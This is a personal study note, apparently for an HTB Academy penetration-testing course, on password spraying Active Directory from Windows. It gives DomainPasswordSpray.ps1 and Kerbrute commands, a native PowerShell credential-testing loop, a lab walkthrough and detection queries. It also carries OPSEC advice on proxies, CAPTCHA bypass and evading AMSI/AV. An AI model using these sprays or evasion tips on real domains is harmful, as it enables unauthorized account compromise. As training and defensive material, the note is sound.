---
tags:
  - cpts
  - active-directory
  - password-spraying
  - windows
  - powershell
  - domainpasswordspray
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🪟 Internal Password Spraying - from Windows

> [!ABSTRACT] Overview
> When operating from a domain-joined Windows host, password spraying becomes significantly more powerful and automated. The **DomainPasswordSpray.ps1** tool leverages domain context to automatically generate user lists, query password policies, and intelligently avoid account lockouts while maximizing attack efficiency.

> [!INFO] Common Windows Attack Contexts
> - **Initial Foothold:** Compromised domain-joined workstation.
> - **Managed Devices:** Client-provided Windows testing environment.
> - **Physical Access:** On-site penetration testing from a Windows VM.
> - **Privilege Escalation:** Authenticated user seeking higher privileges.
> - **Lateral Movement:** Expanding access within the domain environment.

> [!ATTENTION] Key Advantages from Windows
> - **Domain Integration:** Automatic user enumeration directly from Active Directory.
> - **Policy Awareness:** Intelligent lockout threshold detection.
> - **Fine-Grained Control:** Support for Fine-Grained Password Policies (FGPP).
> - **Smart Filtering:** Automatic exclusion of near-lockout and disabled accounts.
> - **Native Tools:** PowerShell-based execution without external binary dependencies.

---

## 🔧 DomainPasswordSpray.ps1

> [!INFO] Tool Overview
> - **Author:** dafthack (Beau Bullock)
> - **Language:** PowerShell
> - **Context:** Domain-joined Windows hosts
> - **Intelligence:** Automatic policy detection and user filtering
> - **Safety:** Built-in lockout prevention mechanisms

> [!CHECK] Automatic Capabilities (When Domain-Joined)
> - Generates user lists directly from Active Directory.
> - Enumerates domain password policies and FGPP.
> - Filters out disabled accounts.
> - Excludes accounts that are within 1 attempt of locking out.
> - Implements intelligent wait times between spray attempts.

### 🚀 Basic Usage

> [!EXAMPLE] Basic Password Spray
> ```powershell
> # Import the module
> Import-Module .\DomainPasswordSpray.ps1
> 
> # Basic password spray with single password
> Invoke-DomainPasswordSpray -Password Welcome1 -OutFile spray_success -ErrorAction SilentlyContinue
> ```

> [!QUOTE] Example Execution Output
> ```powershell
> PS C:\htb> Invoke-DomainPasswordSpray -Password Welcome1 -OutFile spray_success -ErrorAction SilentlyContinue
> 
> [*] Current domain is compatible with Fine-Grained Password Policy.
> [*] Now creating a list of users to spray...
> [*] The smallest lockout threshold discovered in the domain is 5 login attempts.
> [*] Removing disabled users from list.
> [*] There are 2923 total users found.
> [*] Removing users within 1 attempt of locking out from list.
> [*] Created a userlist containing 2923 users gathered from the current user's domain
> [*] The domain password policy observation window is set to 30 minutes.
> [*] Setting a 30 minute wait in between sprays.
> 
> Confirm Password Spray
> Are you sure you want to perform a password spray against 2923 accounts?
> [Y] Yes  [N] No  [?] Help (default is "Y"): Y
> 
> [*] Password spraying has begun with 1 passwords
> [*] Now trying password Welcome1 against 2923 users. Current time is 2:57 PM
> [*] Writing successes to spray_success
> [*] SUCCESS! User:sgage Password:Welcome1
> [*] SUCCESS! User:tjohnson Password:Welcome1
> 
> [*] Password spraying is complete
> ```

---

## ⚙️ Advanced DomainPasswordSpray Usage

> [!EXAMPLE] Multiple Password Spraying
> ```powershell
> # Create password list file
> "Welcome1" | Out-File -FilePath passwords.txt -Encoding ASCII
> "Password123" | Out-File -FilePath passwords.txt -Append -Encoding ASCII
> "Winter2022!" | Out-File -FilePath passwords.txt -Append -Encoding ASCII
> "Spring2024!" | Out-File -FilePath passwords.txt -Append -Encoding ASCII
> 
> # Spray multiple passwords (tool will automatically wait based on lockout observation window)
> Invoke-DomainPasswordSpray -PasswordList passwords.txt -OutFile spray_results -Force
> ```

> [!EXAMPLE] Custom User List (Non-Domain Context)
> If you are *not* domain-joined, you must provide a user list and specify the domain.
> ```powershell
> $users = @("user1", "user2", "user3", "admin", "service")
> $users | Out-File -FilePath custom_users.txt -Encoding ASCII
> 
> Invoke-DomainPasswordSpray -UserList custom_users.txt -Password Welcome1 -Domain inlanefreight.local -OutFile results
> ```

> [!CHECK] Command Parameters Reference
> | Parameter | Description |
> |---|---|
> | `-Password <string>` | Single password to test. |
> | `-PasswordList <string>` | File containing multiple passwords. |
> | `-UserList <string>` | Custom user list (optional if domain-joined). |
> | `-OutFile <string>` | Output file for successful results. |
> | `-Domain <string>` | Target domain (auto-detected if domain-joined). |
> | `-Force` | Skip confirmation prompts. |
> | `-UsernameAsPassword` | Test the username as the password. |

---

## 🎯 HTB Academy Lab Walkthrough

> [!SUCCESS] Lab Question & Solution
> **Question:** *"Using the examples shown in this section, find a user with the password Winter2022. Submit the username as the answer."*
> 
> **Step 1: Connect & Setup**
> ```bash
> # RDP to target machine
> xfreerdp /v:10.129.99.227 /u:htb-student /p:Academy_student_AD!
> ```
> ```powershell
> # Open PowerShell as Administrator and navigate to tools
> cd C:\Tools
> Import-Module .\DomainPasswordSpray.ps1
> ```
> 
> **Step 2: Execute Password Spray**
> ```powershell
> Invoke-DomainPasswordSpray -Password Winter2022 -OutFile winter_spray_results -ErrorAction SilentlyContinue
> ```
> 
> **Step 3: Check Results File**
> ```powershell
> Get-Content winter_spray_results
> # Expected format: [TARGET_USER]:Winter2022
> ```
> 
> **✅ Answer:** `[TARGET_USER]` *(Extract the specific username from your lab's output file, e.g., `jhall` or `mholliday`)*.

---

## 🛠️ Alternative Windows Tools

> [!EXAMPLE] Kerbrute on Windows
> If `DomainPasswordSpray.ps1` is blocked by AMSI/AV, use the compiled Go binary `kerbrute.exe`.
> ```cmd
> kerbrute.exe passwordspray -d inlanefreight.local --dc 172.16.5.5 users.txt Winter2022
> ```

> [!EXAMPLE] Native PowerShell Spraying (No External Tools)
> ```powershell
> function Test-DomainCredential {
>     param($Username, $Password, $Domain)
>     $cred = New-Object System.Management.Automation.PSCredential("$Domain\$Username", (ConvertTo-SecureString $Password -AsPlainText -Force))
>     try {
>         $session = New-PSSession -Credential $cred -ErrorAction Stop
>         Remove-PSSession $session
>         return $true
>     } catch { return $false }
> }
> 
> $users = @("user1", "user2", "admin")
> foreach ($user in $users) {
>     if (Test-DomainCredential -Username $user -Password "Winter2022" -Domain "inlanefreight") {
>         Write-Host "[SUCCESS] $user:Winter2022" -ForegroundColor Green
>     }
> }
> ```

---

## 🛡️ Mitigations & Detection

### 🔐 Defensive Strategies

> [!CHECK] Multi-Factor Authentication (MFA) & Access Restrictions
> - **MFA:** Implement Push, OTP, FIDO2, or Biometrics on *all* external portals and critical applications. *(Note: Some MFA implementations still disclose valid username/password combinations via error messages).*
> - **Least Privilege:** Restrict application access via RBAC. Disable unnecessary service accounts.
> - **Password Hygiene:** Implement password filters to block common dictionary words, seasons (Spring, Winter), and company name variations. Encourage passphrases.
> - **Lockout Policies:** Avoid overly restrictive lockout policies (which cause DoS). Consider progressive delays or account lockout duration vs. manual helpdesk unlock.

### 🔍 Detection & Monitoring

> [!CAUTION] Key Event IDs to Monitor
> - **Event ID 4625 (Account Failed to Log On):** Look for multiple 4625 events in a short time period from the same source IP targeting multiple unique usernames.
> - **Event ID 4771 (Kerberos Pre-authentication Failed):** Indicates LDAP/Kerberos password spraying (often used by sophisticated attackers to avoid SMB 4625 logs).

> [!EXAMPLE] SIEM Query Examples
> **Splunk / PowerShell Query:**
> ```sql
> index=security EventCode=4625 
> | stats count by src_ip, user 
> | where count > 3 
> | stats count by src_ip 
> | where count > 10
> ```
> 
> **Azure Sentinel (KQL):**
> ```kql
> SecurityEvent
> | where EventID == 4625
> | summarize FailedAttempts = count() by SourceIP = IpAddress, TimeGenerated
> | where FailedAttempts > 5
> ```

> [!ATTENTION] Alert Thresholds & Behavioral Analytics
> - 5+ failed logins from a single IP within 5 minutes.
> - 10+ unique usernames targeted from a single source.
> - Failed login attempts outside business hours or geographic anomalies (impossible travel).
> - **Service account lockouts** (highly indicative of spraying, as service accounts rarely mistype passwords).

---

## 🌐 External Password Spraying Targets

> [!INFO] Common External Targets
> When internal access is not yet achieved, attackers target external-facing AD-integrated services:
> - **Microsoft 365 / Exchange:** OWA, Microsoft Teams, OneDrive, Skype for Business.
> - **Remote Access:** RDS Portals, Citrix, VMware Horizon, VPN portals (Fortinet, SonicWall, OpenVPN).
> - **Collaboration:** SharePoint Online, Custom SAML/SSO web applications, Intranet portals.

> [!CAUTION] External Spraying Considerations (OPSEC)
> - **Slower timing:** Use delays to avoid WAF/IPS rate-limiting.
> - **Distributed source IPs:** Route traffic through residential proxies or cloud infrastructure.
> - **User-Agent rotation:** Mimic legitimate browser traffic.
> - **CAPTCHA bypass:** Use OCR tools or captcha-solving APIs if necessary.

---

## ⚡ Quick Reference Commands

> [!EXAMPLE] Essential Commands Cheatsheet
> ```powershell
> # Import and basic spray
> Import-Module .\DomainPasswordSpray.ps1
> Invoke-DomainPasswordSpray -Password Winter2022 -OutFile results -Force
> 
> # Multiple passwords
> Invoke-DomainPasswordSpray -PasswordList passwords.txt -OutFile results -Force
> 
> # Check results
> Get-Content results
> 
> # Kerbrute alternative
> kerbrute.exe passwordspray -d domain.local --dc DC_IP users.txt PASSWORD
> ```

> [!EXAMPLE] Verification Commands
> ```powershell
> # Verify discovered credentials via SMB
> net use \\DC_IP\IPC$ /user:DOMAIN\USERNAME PASSWORD
> 
> # Test WinRM/PowerShell Remoting
> $cred = Get-Credential
> Test-WSMan -ComputerName TARGET -Credential $cred
> ```

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> **Windows Spraying Advantages:**
> - **Automated Intelligence:** Domain-joined context provides automatic user enumeration and policy detection.
> - **Built-in Safety:** `DomainPasswordSpray.ps1` intelligently prevents lockouts by checking `badPwdCount` and FGPP.
> - **Native Integration:** PowerShell-based tools leverage existing Windows infrastructure, often bypassing AV/EDR that flags standalone binaries.
> 
> **Critical Considerations:**
> - **Confirmation Prompts:** The tool requires confirmation for large user lists (use `-Force` to bypass).
> - **Timing Intelligence:** The tool automatically calculates wait periods based on the domain's lockout observation window.
> - **AMSI Bypass:** If `DomainPasswordSpray.ps1` is caught by AMSI, fallback to `kerbrute.exe` or native `New-PSSession` loops.
> 
> **Post-Success Actions:**
> 1. **Immediate Validation:** Test discovered credentials against multiple services (SMB, WinRM, RDP, OWA).
> 2. **Privilege Assessment:** Determine access levels and group memberships via BloodHound/PowerView.
> 3. **Lateral Movement:** Use credentials to pivot to higher-value targets.
> 
> *Windows-based password spraying combines the power of domain integration with intelligent automation - making it one of the most effective and safest credential discovery methods in Active Directory environments.*